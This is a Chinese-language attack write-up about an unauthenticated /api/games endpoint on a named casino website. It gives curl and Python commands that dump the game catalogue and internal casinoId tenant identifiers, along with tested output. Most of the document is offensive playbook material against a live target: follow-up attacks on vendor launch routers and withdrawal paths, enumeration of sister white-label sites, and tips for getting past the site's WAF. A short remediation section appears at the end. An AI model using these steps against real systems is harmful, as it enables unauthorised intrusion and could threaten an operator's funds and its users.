# /api/games 未授权读取全量游戏目录与内部 casinoId

## 原理与适用面
站点是白标 casino 门户（Angular SPA + 自研 `/api` 后端）。`/api/games` 是供前端做站点初始化/游戏列表渲染的聚合接口，服务端未挂任何鉴权中间件，因此匿名即可拉全量。返回体是一个大 JSON，除游戏列表外还夹带了落地页模板与注册表单模型，属于典型的「初始化接口把内部配置一起吐出来」。

适用面：任何 SPA 站点中形如 `/api/games`、`/api/config`、`/api/site/init`、`/api/bootstrap` 的初始化聚合接口，都值得匿名打一发（这类接口常被开发者当成"公开配置"而漏掉鉴权）。

## 前置条件
- 能访问 `https://<站点>`，无需账号、Cookie、Token；
- 该路由不在前端 bundle 的端点清单里（本例 /dist 主包 258 个端点中无 `/api/games`），因此需要字典枚举或从历史版本/同套站群情报里拿到路径。

## 复现步骤与判据

### 1. 定性
```bash
curl -sk -o /tmp/games.json -w '%{http_code} %{size_download} %{content_type}\n' \
  https://www.veravegas.com/api/games
```
实测：`200 203924 application/json; charset=UTF-8`

判据：**HTTP 200 + `application/json` + 200KB 级 body + body 以 `{"model":{` 开头**。三个条件同时满足才认定为真实业务响应，避免把 SPA 兜底的 HTML 或错误壳当成漏洞。

### 2. 解析与情报提取
```bash
python3 - <<'EOF'
import json
d = json.load(open('/tmp/games.json'))
print('top keys:', sorted(d.keys()))
print('games len =', len(d.get('games', [])))
for g in d['games'][:3]:
    print(g.get('title'), '|', g.get('url'))
print('casinoName =', d.get('casinoName'))
print('casinoServiceDomain =', d.get('casinoServiceDomain'))
EOF
```
实测输出要点：
- `top keys = ['affiliateSlug','background','coBrandSlug','formElements','games','keywords','landingpage','model','registrationFormular','seo',...,'casinoServiceDomain','casinoName']`
- `games len = 129`
- `games[0] = {"id":"64806d6fd59b2c5f8e7b4442","title":"7 Supernova Fruits","slug":"7-supernova-fruits","url":"https://router.apparatgaming.net/game?casinoId=whow&gameId=apparat_7supernovafruits", ...}`
- 另有 `casinoId=whow-production`（`https://router-dot-ufg-f2p.appspot.com/game?casinoId=whow-production&gameId=bw_secretmission`）
- 全文件 `grep -c whow` = 187

### 3. 阴性对照（非常重要）
```bash
curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' https://www.veravegas.com/api/zzqqxx123
```
实测：`301 https://www.veravegas.com`（len=0）

说明该站对未知路由一律 301 回站点根（SPA 兜底），所以 `/api/games` 返回 200 JSON 不可能来自兜底 ⇒ 路由真实存在且无鉴权。

### 4. Cookie 对照
带会话 Cookie 再打一次 `/api/games`：本例返回 **2071B 的 cacheWarmup 形态**（仍是真实 handler，只是走了另一分支）。这条对照用于解释"为什么带 Cookie 反而更小"，不要因此误判为需要登录或接口失效。

## 泄露内容分级
| 字段 | 内容 | 利用价值 |
|---|---|---|
| `games[129]` | 游戏 id/title/slug/封面/供应商 | 供应链与在营游戏枚举 |
| `games[*].url` | 上游 launch router URL，含 `casinoId=whow` / `whow-production` | **运营商内部租户标识**，可用于伪造/复用 launch 链接、横向到供应商 router |
| `model` / `landingpage` | scss、js、base64 图片等模板 | 前端模板与品牌信息 |
| `formElements` / `registrationFormular` | 注册表单模型 | 注册接口字段推测 |
| `casinoServiceDomain` / `casinoName` | 站点自身服务域名与品牌名 | 同套站群关联 |

**不含**：`merchant`、`secret`、`apiKey`、`signature`、私钥、数据库连接串（已全量 grep 确认）。因此它是 recon 级泄露，不能单独推进到资金面。

## 边界与后续
- 该接口是只读 GET，无写入面，别在它上面尝试写操作；
- 拿到 `casinoId` 后，正确的下一步是打供应商 router（`<vendor>-router` 域名 + `casinoId` + `gameId`）看是否存在 launch token 校验缺失，以及站内 `/api/my-jackpot/*`、`/withdrawal` 等资金路径；
- 若目标是站群，可用同一路径打同套系统的其他白标域名，通常返回各自的 casinoId（用于确认租户归属）。

## 失败常见原因
- **301/302 到站点根或 index.html**：路由不存在，被 SPA 兜底。换候选路径：`/api/v1/games`、`/api/game/list`、`/api/site/games`、`/games`、`/api/config`；
- **401/403 JSON**：该版本补了鉴权，转去找未纳入鉴权的初始化接口或其他前缀；
- **WAF 直接断连**：该站前置华为 CloudWAF + ELB，带常规浏览器 UA、走 HTTP/2 重试；必要时降速到 ≤2 rps；
- **body 极小（KB 级以下）**：可能命中缓存预热/空壳分支，检查是否携带了会话 Cookie、是否被 CDN 缓存了别的变体；
- **JSON 解析失败**：先用 `file`/`head -c 200` 确认不是 HTML 兜底页。

## 修复建议
- 对 `/api/games` 增加鉴权或至少做来源校验（该接口若确需公开，应改为只返回展示所需最小字段）；
- 不要把 `casinoId`、上游 router 完整 URL、模板 scss/js/base64 资源混在给前端的初始化响应里；租户标识只应在服务端使用；
- 统一未知 `/api/*` 返回 404 JSON，而不是 301 回站点根——301 兜底会让所有枚举结果失真，也让真实 handler 更难与兜底区分。